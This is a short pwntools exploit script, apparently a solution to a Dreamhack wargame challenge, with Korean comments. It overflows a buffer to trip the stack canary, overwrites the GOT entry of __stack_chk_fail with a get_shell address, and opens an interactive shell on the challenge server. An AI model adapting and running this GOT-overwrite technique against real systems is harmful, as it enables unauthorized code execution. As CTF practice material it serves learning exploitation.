from pwn import *

# dreamhack 서버 접속
host = "host3.dreamhack.games"
port = 20110

p = remote(host, port)

# Canary를 오염시키기 위한 데이터 전송
# buf(64) + canary(8) + SFP(8) + RET(8) ... 
# 대충 80정도 때리면 적당히 덮일 것이다. RET에 도달할 필요가 없으므로 이렇게 진행했다.
payload = b"A" * 80
p.send(payload)

# Addr 입력 (__stack_chk_fail의 GOT 주소)
p.sendlineafter(b"Addr : ", b"6295584")

# Value 입력 (get_shell 주소)
p.sendlineafter(b"Value : ", b"4196586")

# 쉘 획득
p.interactive()
